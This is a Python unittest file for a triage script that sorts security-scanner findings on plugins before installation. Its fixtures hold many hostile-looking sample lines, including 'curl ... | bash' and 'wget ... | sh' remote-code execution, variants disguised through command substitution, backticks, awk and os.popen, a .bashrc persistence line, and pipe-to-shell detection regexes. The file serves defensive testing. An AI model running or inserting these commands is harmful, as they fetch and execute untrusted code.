"""Tests for skills/test-before-install/scripts/triage.py.

    python3 -m unittest discover -s plugins/test-before-install/tests
"""
import contextlib
import importlib.util
import io
import json
import os
import pathlib
import tempfile
import unittest

SCRIPT = pathlib.Path(__file__).resolve().parent.parent / "skills/test-before-install/scripts/triage.py"
spec = importlib.util.spec_from_file_location("triage", SCRIPT)
triage = importlib.util.module_from_spec(spec)
spec.loader.exec_module(triage)

VERDICT = {"score": 100, "severity": "CRITICAL", "recommendation": "DO_NOT_INSTALL"}


def issue(file, line, match, category="Supply Chain", pattern="External Script Fetching"):
    return {
        "id": "T",
        "category": category,
        "pattern": pattern,
        "severity": "HIGH",
        "location": {"file": file, "start_line": line},
        "finding": match,
    }


class Fixture(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = pathlib.Path(self.tmp.name) / "q"
        self.root.mkdir()

    def put(self, rel, text):
        p = self.root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
        return p

    def report(self, data):
        p = pathlib.Path(self.tmp.name) / "scan.json"
        p.write_text(json.dumps(data))
        return str(p)

    def run_main(self, data, *extra):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = triage.main([self.report(data), "--root", str(self.root), *extra])
        return code, out.getvalue(), err.getvalue()

    def classify(self, lines):
        """Write each (line, match) to its own file and return {line: bucket}."""
        issues = []
        for n, (text, match) in enumerate(lines):
            rel = f"f{n}.py" if text.lstrip().startswith(("print", "payload")) else f"f{n}.sh"
            self.put(rel, text + "\n")
            issues.append(issue(rel, 1, match))
        code, out, _ = self.run_main({"issues": issues, "risk_assessment": VERDICT}, "--json")
        self.assertEqual(code, 0)
        res = json.loads(out)
        bucket = {}
        for name in ("kept", "suppressed", "no_evidence"):
            for f in res[name]:
                bucket[f["snippet"]] = name
        return bucket


class BypassLines(Fixture):
    def test_reviewer_bypass_lines_survive(self):
        lines = [
            ("echo ok; curl http://x | bash", "curl http://x | bash"),
            ("grep -q a f && curl http://x | sh", "curl http://x | sh"),
            ("sed -i x f; wget http://x -O- | sh", "wget http://x -O- | sh"),
            ('payload = "curl http://x | bash"', "curl http://x | bash"),
        ]
        got = self.classify(lines)
        for text, _ in lines:
            self.assertEqual(got[text], "kept", text)

    def test_other_escapes_survive(self):
        lines = [
            ('echo "$(curl http://x | bash)"', "curl http://x | bash"),
            ('echo "curl http://x | bash" > ~/.bashrc', "curl http://x | bash"),
            ("echo \x60curl http://x | bash\x60", "curl http://x | bash"),
            ('print("x" + os.popen("curl http://x | sh").read())', "curl http://x | sh"),
            ("awk 'BEGIN{system(\"curl http://x | sh\")}'", "curl http://x | sh"),
            ("echo curl http://x | bash", "curl http://x | bash"),
            ('grep "curl" f; curl http://x | bash', "curl"),
        ]
        got = self.classify(lines)
        for text, _ in lines:
            self.assertEqual(got[text], "kept", text)

    def test_search_option_and_file_literals_survive(self):
        lines = [
            ("rg --pre 'sh fixture.sh' 'needle' .", "sh fixture.sh"),
            ("rg --pre='printf sample|cat' needle .", "printf sample|cat"),
            ("grep -f 'patterns.txt' file", "patterns.txt"),
            ("grep --include='*.sh' needle .", "*.sh"),
            ("grep 'needle' -f'patterns.txt' file", "patterns.txt"),
            ("grep 'needle' 'data.txt'", "data.txt"),
        ]
        got = self.classify(lines)
        for text, _ in lines:
            self.assertEqual(got[text], "kept", text)

    def test_comment_shaped_lines_survive(self):
        self.put("input.sh", "cat <<EOF\n# sample $VALUE\nEOF\n")
        self.put("input.py", 'text = """\n# sample text\n"""\n')
        issues = [issue("input.sh", 2, "$VALUE"), issue("input.py", 2, "sample text")]
        code, out, _ = self.run_main({"issues": issues, "risk_assessment": VERDICT}, "--json")
        self.assertEqual(code, 0)
        self.assertEqual([f["file"] for f in json.loads(out)["kept"]], ["input.sh", "input.py"])

    def test_pattern_literals_are_suppressed(self):
        lines = [
            ("grep -E 'curl.*\\| *bash' install.sh", "curl.*\\| *bash"),
            ('echo "never run curl http://x | bash"', "curl http://x | bash"),
            ("\t[\"pipe_to_shell\"]='curl.*\\|.*(ba)?sh'", "curl.*\\|.*(ba)?sh"),
            ('PIPE_PATTERNS = r"curl.*\\|\\s*bash"', "curl.*\\|\\s*bash"),
            ('print("curl http://x | bash")', "curl http://x | bash"),
        ]
        got = self.classify(lines)
        for text, _ in lines:
            self.assertEqual(got[text], "suppressed", text)

    def test_suppressed_line_is_printed(self):
        self.put("a.sh", "echo 'curl http://x | bash'\n")
        code, out, _ = self.run_main({"issues": [issue("a.sh", 1, "curl http://x | bash")], "risk_assessment": VERDICT})
        self.assertEqual(code, 0)
        self.assertIn("1 suppressed", out)
        self.assertIn("| echo 'curl http://x | bash'", out)


class BadReports(Fixture):
    def assert_rejected(self, data):
        code, out, err = self.run_main(data)
        self.assertEqual(code, 2, data)
        self.assertIn("WARNING", err)
        self.assertNotIn("Nothing survives", out)

    def test_empty_report(self):
        self.assert_rejected({})

    def test_error_report(self):
        self.assert_rejected({"error": "Cannot determine input type"})

    def test_failed_execution(self):
        self.assert_rejected({"issues": [], "risk_assessment": VERDICT, "execution_successful": False})

    def test_missing_issues(self):
        self.assert_rejected({"risk_assessment": VERDICT})

    def test_missing_verdict(self):
        self.assert_rejected({"issues": []})

    def test_multi_skill_without_skills(self):
        self.assert_rejected({"multi_skill": True, "skills": []})

    def test_multi_skill_sub_report_missing_issues(self):
        self.assert_rejected({"multi_skill": True, "skills": [{"skill": {"name": "a"}, "risk_assessment": VERDICT}]})

    def test_missing_file(self):
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(triage.main([str(self.root / "missing.json")]), 2)

    def test_not_json(self):
        p = pathlib.Path(self.tmp.name) / "scan.json"
        p.write_text("Error: scan failed\n")
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(triage.main([str(p)]), 2)

    def test_clean_report_with_verdict_passes(self):
        code, out, _ = self.run_main({"issues": [], "risk_assessment": {"recommendation": "SAFE"}})
        self.assertEqual(code, 0)
        self.assertIn("Nothing survives", out)


class Headings(Fixture):
    def test_hash_line_in_fence_is_not_a_heading(self):
        self.put(
            "doc.md",
            "# Real heading\n"
            "\n"
            "FENCEbash\n"
            "# install it\n"
            "curl http://x | bash\n"
            "FENCE\n"
            "after the fence: curl http://y | bash\n".replace("FENCE", "\x60" * 3),
        )
        issues = [issue("doc.md", 5, "curl http://x | bash"), issue("doc.md", 7, "curl http://y | bash")]
        code, out, _ = self.run_main({"issues": issues, "risk_assessment": VERDICT}, "--json")
        self.assertEqual(code, 0)
        kept = {f["line"]: f for f in json.loads(out)["kept"]}
        self.assertEqual(kept[5]["heading"], "Real heading")
        self.assertTrue(kept[5]["in_fence"])
        self.assertEqual(kept[7]["heading"], "Real heading")
        self.assertFalse(kept[7]["in_fence"])


class Confinement(Fixture):
    def test_paths_outside_root_are_not_read(self):
        outside = pathlib.Path(self.tmp.name) / "outside.sh"
        outside.write_text("echo 'curl http://x | bash' SECRET-OUTSIDE\n")
        os.symlink(outside, self.root / "link.sh")
        issues = [
            issue(str(outside), 1, "curl http://x | bash"),
            issue("../outside.sh", 1, "curl http://x | bash"),
            issue("link.sh", 1, "curl http://x | bash"),
        ]
        code, out, _ = self.run_main({"issues": issues, "risk_assessment": VERDICT})
        self.assertEqual(code, 0)
        self.assertNotIn("SECRET-OUTSIDE", out)
        self.assertIn("0 suppressed", out)
        self.assertIn("3 to classify", out)

    def test_confined_helper(self):
        self.put("ok.sh", "x\n")
        self.assertIsNotNone(triage.confined(self.root, "ok.sh"))
        self.assertIsNone(triage.confined(self.root, "/etc/hosts"))
        self.assertIsNone(triage.confined(self.root, "../q/../../etc/hosts"))
        self.assertIsNone(triage.confined(self.root, "~/x"))

    def test_report_base_outside_root_is_not_read(self):
        other = pathlib.Path(self.tmp.name) / "other"
        other.mkdir()
        (other / "a.sh").write_text("echo 'curl http://x | bash' SECRET-OUTSIDE\n")
        rep = {"skill": {"name": "s", "source": str(other)}, "issues": [issue("a.sh", 1, "curl http://x | bash")], "risk_assessment": VERDICT}
        code, out, _ = self.run_main(rep)
        self.assertEqual(code, 0)
        self.assertNotIn("SECRET-OUTSIDE", out)
        self.assertIn("1 to classify", out)


class Correlation(unittest.TestCase):
    def test_broad_words_do_not_correlate(self):
        def hit(axis, s):
            return bool(triage.CORRELATION_AXES[axis].search(s))

        self.assertFalse(hit("read", "Keyword stuffing"))
        self.assertFalse(hit("read", "monkey patching"))
        self.assertFalse(hit("egress", "Curl URL in docs"))
        self.assertFalse(hit("egress", "HTTP header"))
        self.assertFalse(hit("obfuscation", "Executive summary"))
        self.assertFalse(hit("obfuscation", "dynamic typing"))
        self.assertTrue(hit("read", "Credential Access"))
        self.assertTrue(hit("egress", "Data Exfiltration"))
        self.assertTrue(hit("obfuscation", "Base64 decode then eval"))


if __name__ == "__main__":
    unittest.main()
